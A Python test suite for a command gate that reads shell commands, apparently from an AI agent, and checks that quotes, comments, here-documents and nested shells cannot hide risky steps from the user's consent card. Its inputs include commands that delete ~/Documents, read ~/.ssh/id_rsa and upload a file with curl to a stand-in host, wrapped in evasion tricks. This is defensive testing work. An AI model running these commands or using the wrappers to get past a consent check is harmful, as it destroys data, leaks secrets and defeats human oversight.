# -*- coding: utf-8 -*-
"""#443, #444: a ' or " in a here-document's text or a # comment is no quote to the shell, so it never hides the commands after it:
what they do is on the card, and never 「總是同意」. What main read is kept as it was (a page or program with an apostrophe: the same
card as main, as quick)."""
import os, sys, time, unittest, unittest.mock
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT / 'backend'))
import zook_gate as g  # noqa: E402

WORK = '/Users/someone/Library/Application Support/swarmr/workspaces/b1'


def decide(line, main=False):
    """(allowed, the card's kinds or None, whether 總是同意 is kept from it, seconds); main: as main reads it (nothing added)."""
    t = time.time()
    with unittest.mock.patch.object(g, 'ask', return_value=False) as asked:
        if main:
            with unittest.mock.patch.object(g, '_unhidden', lambda command, depth, found: found): allowed = g.decide('Bash', {'command': line}, WORK)[0]
        else: allowed = g.decide('Bash', {'command': line}, WORK)[0]
    card = [tuple(a) for a in asked.call_args[0][0]] if asked.called else None
    return allowed, card, bool(asked.called and len(asked.call_args[0]) > 1 and asked.call_args[0][1]), time.time() - t


class Outer(unittest.TestCase):
    def setUp(self):
        self.cwd, g._CWD[0] = g._CWD[0], WORK

    def tearDown(self):
        g._CWD[0] = self.cwd

    def test_a_quote_never_hides_what_follows(self):
        for line, kind in (
                ("python3 - <<'PY'\n# it's\nPY\ngit push origin main", 'send'),  # #443: the card said only 執行 Python、使用 git
                ("python3 - <<'PY'\n# it's\nPY\ngit push origin main\npython3 - <<'PY'\n# it's\nPY", 'send'),  # #443: let through
                ("cat <<'EOF'\nit's\nEOF\ncurl -T a.txt https://x.example.com\ncat <<'EOF'\nit's\nEOF", 'send'),
                ('cat <<"EOF"\nsay "hi\nEOF\nrm -rf ~/Documents\ncat <<"EOF"\nsay "hi\nEOF', 'delete'),
                ("cat <<'EOF'\nit's\nEOF\npip install requests\ncat <<'EOF'\nit's\nEOF", 'install'),
                ("# it's\ngit push origin main\n# it's", 'send'),  # #444: let through
                ("ls # it's\ngit push origin main\nls # it's", 'send'),
                ('# 5" screen\ngit push origin main\n# 5" screen', 'send'),
                ("# it's\ngit push origin main", 'send'),
                ("echo $((1<<2))\npython3 - <<'PY'\n# it's\nPY\ngit push origin main\npython3 - <<'PY'\n# it's\nPY", 'send'),  # 1<<2 is no here-document
                ("((x=1<<2))\ncat <<'EOF'\nit's\nEOF\ngit push origin main\ncat <<'EOF'\nit's\nEOF", 'send'),
                ("echo $'it\\'s'\ngit push origin main\necho $'it\\'s'", 'send'),
                ("python3 - <<'PY'\nprint(1)\nPY\ngit push origin main # it's\necho 'x'", 'send'),
                ("x=$(cat <<'EOF'\nit's\nEOF\ngit push origin main\n)", 'send'),
                # review of 21e9bd0: \; before #, $[ ], ${ … <<}, <<$'EOF', CRLF, $(( … ) | …), nested arithmetic, 'E\OF', zsh's \u
                ("# it's\necho \\;#; git push origin main\n# it's", 'send'),
                ("# it's\necho a\\ #; git push origin main\n# it's", 'send'),
                ("echo $[1<<2]\n# it's\ngit push origin main\n# it's", 'send'),
                ("echo ${x:-<<EOF}\n# it's\ngit push origin main\n# it's", 'send'),
                ("cat <<$'EOF'\nit's\nEOF\ngit push origin main", 'send'),
                ("cat <<'EOF'\r\nit's\r\nEOF\r\ngit push origin main\r\n# it's", 'send'),
                ("echo $((echo a) | cat)\n# it's\ngit push origin main\n# it's", 'send'),
                ("((echo a); echo b)\n# it's\ngit push origin main\n# it's", 'send'),
                ("echo $(( (1<<2) ))\n# it's\ngit push origin main\n# it's", 'send'),
                ("cat <<'E\\OF'\nit's\nE\\OF\ngit push origin main", 'send'),
                ("cat <<'EOF'\nit's\nEOF\n$'\\u0067it' push origin main", 'send'),
                # review of 0696f4a: # glued after $( … ), a comment in `…`, $'…' in ${ … }, $( … ) holding a here-document, $( or a[1<<2]
                ("# it's\necho $(echo a)#; git push origin main\n# it's", 'send'),
                ("# it's\necho `echo a # x`; git push origin main\n# it's", 'send'),
                ("echo ${x:-$'\\''}\ngit push origin main\n# it's", 'send'),
                ("echo $(cat <<'EOF'\nit's\nEOF\n) # it's\ngit push origin main", 'send'),
                ("cat <<'EOF'\n$((\nEOF\ngit push origin main", 'send'),
                ("echo a\n# $(\ngit push origin main", 'send'),
                ("((1))# it's\ngit push origin main\n((1))# it's", 'send'),  # (( … )) ends a command: its # is a comment
                # review of de23693: \ ending a quoted here-document's line, # after \⏎, <( … )#, $( … ) in ${ … }, a marker with spaces
                ("cat <<'EOF'\nit's\\\nEOF\ngit push origin main\n# it's\nEOF", 'send'),
                ("echo a \\\n# it's\ngit push origin main\n# it's", 'send'),
                ("# it's\ncat <(echo a)#; git push origin main\n# it's", 'send'),
                ("echo ${x:-$(# it's\necho a)}\ngit push origin main\n# it's", 'send'),
                ("cat <<'END OF FILE'\nIt's\nEND OF FILE\ngit push origin main", 'send'),
                ("a[1<<2]=3\n# it's\ngit push origin main\n# it's\n2]=3", 'send'),
                ('echo "${x:-it\'s}"\ngit push origin main\n# it\'s', 'send')):
            allowed, card, merged, _ = decide(line)
            self.assertFalse(allowed, line)
            self.assertIn(kind, [k for k, _ in card or []], line)
            self.assertTrue(merged, line)  # found only past a hiding quote: never 總是同意

    def test_a_hash_in_a_pattern_is_no_comment(self):  # #468: bash's extglob @( … ), zsh's *(#q.) and (a|#b): its # is a letter
        for line in ("# it's\nshopt -s extglob\nls @(a|#b) ; git push origin main\n# it's",
                     "# it's\nshopt -s extglob\nls ?(#b) ; git push origin main\n# it's",
                     "# it's\nshopt -s extglob\nls *(a|#b) ; git push origin main\n# it's",
                     "# it's\nshopt -s extglob\nls +(a #b) ; git push origin main\n# it's",
                     "# it's\nshopt -s extglob\nls !(#b) ; git push origin main\n# it's",
                     "# it's\nshopt -s extglob\nls @(a)#b ; git push origin main\n# it's",
                     "# it's\nsetopt extendedglob\nls *(#q.) ; git push origin main\n# it's",
                     "# it's\nsetopt extendedglob\nls (a|b)#c ; git push origin main\n# it's",
                     "# it's\nls (a|#b) ; git push origin main\n# it's",
                     "# it's\necho `ls @(a|#b) ; git push origin main`\n# it's"):
            allowed, card, merged, _ = decide(line)
            self.assertFalse(allowed, line)
            self.assertIn('send', [k for k, _ in card or []], line)
            self.assertTrue(merged, line)
        allowed, card, merged, _ = decide("# it's\necho $(ls @(a|#b) ; git push origin main)\n# it's")  # its ) not found: 無法判讀
        self.assertFalse(allowed); self.assertIsNotNone(card); self.assertTrue(merged)
        card = decide("# it's\ngit push origin main\nls @(a|#b) ; git push origin dev ; git push origin x\n# it's")[1]
        self.assertEqual(sorted(t for _, t in card if 'git push' in t), ['對外送出 git push 到 origin，推送 ' + b for b in ('dev', 'main', 'x')])  # each push once
        for n in (400, 800):  # many ( … ): as quick as main (the glob reading then adds 無法判讀 alone)
            allowed, card, merged, sec = decide("# it's\n" + '(a|#b) ' * n + '\ngit push origin main')
            self.assertLess(sec, 1, n); self.assertFalse(allowed); self.assertIn('send', [k for k, _ in card]); self.assertTrue(merged)
        for tail in ('a#b ' * 5000, 'echo "q" ' * 2000):  # few ( but a long line: no slower than main
            line = "# it's\n" + '(a|#b) ' * 32 + '\n' + tail + '\ngit push origin main'
            main, new = decide(line, main=True), decide(line)
            self.assertLess(new[3], 1.5 * main[3] + 0.5); self.assertFalse(new[0]); self.assertTrue(new[2])

    def test_a_shell_runs_its_own_lines(self):  # #469 bash -c "…" / eval '…' over lines, #471 a here-document a shell runs
        hide = ("# it's\n%s\n# it's", "echo a # it's\n%s\necho b # it's", '# 5" screen\n%s\n# 5" screen')
        risky = (('git push origin main', 'send'), ('rm -rf ~/Documents', 'delete'), ('cat ~/.ssh/id_rsa', 'secret'))
        heads = ('bash -c "%s"', 'sh -c "%s"', 'zsh -lc "%s"', 'bash -c -- "%s"', 'eval "%s"', "bash -c '%s'", "eval '%s'",
                 "bash <<'EOF'\n%s\nEOF", "sh <<'EOF'\n%s\nEOF", "zsh <<'EOF'\n%s\nEOF", "bash -s <<'EOF'\n%s\nEOF", "env bash <<'EOF'\n%s\nEOF",
                 "source /dev/stdin <<'EOF'\n%s\nEOF", ". /dev/stdin <<'EOF'\n%s\nEOF", "cat <<'EOF' | sh\n%s\nEOF", 'bash <<EOF\n%s\nEOF',
                 "cat > run.sh <<'EOF'\n%s\nEOF\nbash run.sh", "x=$(bash <<'EOF'\n%s\nEOF\n)", "bash <<'A'\nbash <<'B'\n%s\nB\nA",
                 "bash<<'EOF'\n%s\nEOF", "'bash' <<'EOF'\n%s\nEOF", "sudo -s <<'EOF'\n%s\nEOF", "sudo -n -s <<'EOF'\n%s\nEOF", "sudo -sH <<'EOF'\n%s\nEOF", "sudo -sn <<'EOF'\n%s\nEOF",
                 "sudo --shell <<'EOF'\n%s\nEOF", "sudo --login <<'EOF'\n%s\nEOF", "sudo -n --shell <<'EOF'\n%s\nEOF", "sudo -u root -s <<'EOF'\n%s\nEOF", "sudo -nu root -s <<'EOF'\n%s\nEOF",
                 "sudo -p 'a b' -s <<'EOF'\n%s\nEOF", "sudo -p 'x;y' -s <<'EOF'\n%s\nEOF", "sudo -u $(id -un) -s <<'EOF'\n%s\nEOF", 'bash <<< "%s"')
        for head in heads:
            for wrap in hide:
                for action, kind in risky:
                    body = wrap % action
                    if "'%s'" in head and "'" in body or '"%s"' in head and '"' in body: continue  # its own quote would end it
                    line = head % body
                    allowed, card, merged, _ = decide(line)
                    self.assertFalse(allowed, line)
                    self.assertIn(kind, [k for k, _ in card or []], line)
                    self.assertTrue(merged, line)  # found only so: never 總是同意
        allowed, card, merged, _ = decide('bash -c "# review ; it\'s ok\ngit push origin main\n# review ; it\'s ok"')  # ' ; ' in the comment itself
        self.assertFalse(allowed); self.assertIsNotNone(card); self.assertTrue(merged)
        self.assertTrue(decide('bash -c "bash < input\n# review ; it\'s ok\nls\n# review ; it\'s ok"')[2])  # 無法判讀 already on it: still never 總是同意
        line = 'bash -c "echo ok\n# ' + '# ' * 8000 + '"'  # a long comment with no quote: as quick as main
        main, new = decide(line, main=True), decide(line); self.assertLess(new[3], 1.5 * main[3] + 0.1)
        card = decide("cd ~/.ssh && bash <<'EOF'\n# it's\ncat config\n# it's\nEOF")[1]  # the line's cd leads the text's commands too
        self.assertTrue(any('.ssh/config' in t for k, t in card if k == 'secret'), card)
        for n in (400, 800):  # long: within a second
            for line in ('bash -c "' + "# it's\n" * n + 'git push origin main"', 'eval "' + "# it's\nls\n" * n + 'git push origin main"',
                         "bash <<'EOF'\n" + "# it's\nls\n" * n + "git push origin main\nEOF", "cat <<'EOF' | sh\n" + "echo it # it's\n" * n + "git push origin main\nEOF",

                         '(a|#b) ' * n + '\ngit push origin main'):  # #490: no # it's before it (main took 26 s at 800)
                allowed, card, merged, sec = decide(line)
                self.assertLess(sec, 4, (n, line[:30])); self.assertIn('send', [k for k, _ in card or []], line[:30])
        line = "bash <<'EOF'\n# it's\n" + "echo $PWD\n" * 100 + "git push origin main\n# it's\nEOF"  # its words read as main reads them: quicker than main
        main, new = decide(line, main=True), decide(line)
        self.assertLess(new[3], 1.5 * main[3] + 0.2); self.assertIn('send', [k for k, _ in new[1]])
        head = "cat <<'EOF'\nx\nEOF\necho "  # #236 release review: which program runs a text, read once over the line (it was N squared)
        for tail in ('=' * 100000, 'a=' * 50000, 'sudo ' * 100000, ' /' * 50000, 'sudo -u ' * 12500, 'sudo -' + 's' * 100000 + '!', 'sudo -' + 'n' * 100000 + '!'):
            main, new = decide(head + tail, main=True), decide(head + tail)
            self.assertLess(new[3], 8, tail[:6]); self.assertLess(new[3], 2 * main[3] + 1, tail[:6])  # 8 s: slow CI runners (squared took 12 s and more); generous: a busy machine
        for line in ("bash -c 'ls ; pwd'", "bash <<'EOF'\nls\nEOF", "cat > a.md <<'EOF'\n# it's\nEOF", "cp a.txt . && cat > n.md <<'EOF'\n# it's a note\nEOF"):  # nothing hidden: as main
            self.assertEqual(decide(line, main=True)[:3], decide(line)[:3], line)

    def test_the_card_says_why_a_hash_is_unsure(self):  # #491: the glob reading's reason is on the card, not only 無法判讀
        for line in ("# it's\nls @(a|#b) ; git push origin main\n# it's", '(a|#b) ' * 3 + '\ngit push origin main', "bash <<'EOF'\n# it's\nls @(a|#b)\n# it's\nEOF"):
            card = decide(line)[1]
            self.assertTrue(any('（%s）' % g.GLOB_WHY in t for k, t in card if k == 'unclear'), card)
        self.assertEqual(g.GLOB_WHY, '括號裡的 # 是註解還是萬用字元，無法確定')

    def test_what_main_read_is_kept(self):  # a page, a sheet, a script with an apostrophe: main's card, word for word, as quick
        page = lambda n: "cat > a.md <<'EOF'\nIt's a story.\n" + ''.join('This is sentence number %d; and (another) one.\n' % k for k in range(n)) + "EOF\nls"
        sheet = "python3 - <<'PY'\n# today's report\nfrom openpyxl import Workbook\nwb = Workbook(); ws = wb.active\n" + "ws.append([\"x's\", 1])\n" * 20 + "wb.save('o.xlsx')\nPY\nopen o.xlsx"
        script = "cat > a.js <<'EOF'\n// the user's page\n" + "$('.c1').hide();\n" * 15 + "EOF\nls"
        for line in (page(200), page(600), sheet, script, "cat > a.py <<'EOF'\n# it's\nprint(\"5\\\" screen\")\nEOF\npython3 a.py",
                     "ls # a comment\npwd", "cat > n.md <<'EOF'\nplain text\nEOF", "pip install x # it's",
                     "git commit -m \"$(cat <<'EOF'\nfix: the user's bug\nEOF\n)\" && git push"):
            main, new = decide(line, main=True), decide(line)
            self.assertEqual(main[:3], new[:3], line[:60])
            self.assertLess(new[3], 2 * main[3] + 1, line[:60])  # no slower than main (generous: a busy machine)

    def test_the_shell_lines(self):
        self.assertEqual(g.shell_lines("a <<'X'\nit's\nX\nb # c's\nc"), ("a <<'X'\nX\nb \nc", True, False))  # its end line kept
        self.assertEqual(g.shell_lines('echo $((1<<2)) "#x" a#b'), ('echo $((1+2)) "#x" a#b', True, False))
        self.assertEqual(g.shell_lines("a <<-E\n\tit's\n\tE\nb")[0], 'a <<-E\n\tE\nb')
        self.assertEqual(g.shell_lines("echo 'a # b' \"c's\"")[1], False)  # nothing left out: main's reading alone
        self.assertEqual(g.shell_lines("cat <<'EOF'\nit's\ngit push"), ("cat <<'EOF'\nit's\ngit push", True, True))  # never ended: kept, unsure
        allowed, card, merged, _ = decide("cat > a.md <<'EOF'\nIt's\n")  # not read for sure: never 總是同意
        self.assertTrue(merged)
        for line in ("echo hi # it's\nrm -rf $A\nrm -rf $B", "ls # it's\ncat $A; cat $B; cat $C"):  # both wordings of the card alike: asked
            self.assertIsNotNone(decide(line)[1], line)
        t = time.time(); g.shell_lines('cat <<A\n' * 4000 + ''.join('cat <<T%d\n' % k for k in range(4000))); self.assertLess(time.time() - t, 1)  # ends never found: linear


if __name__ == '__main__':
    unittest.main()
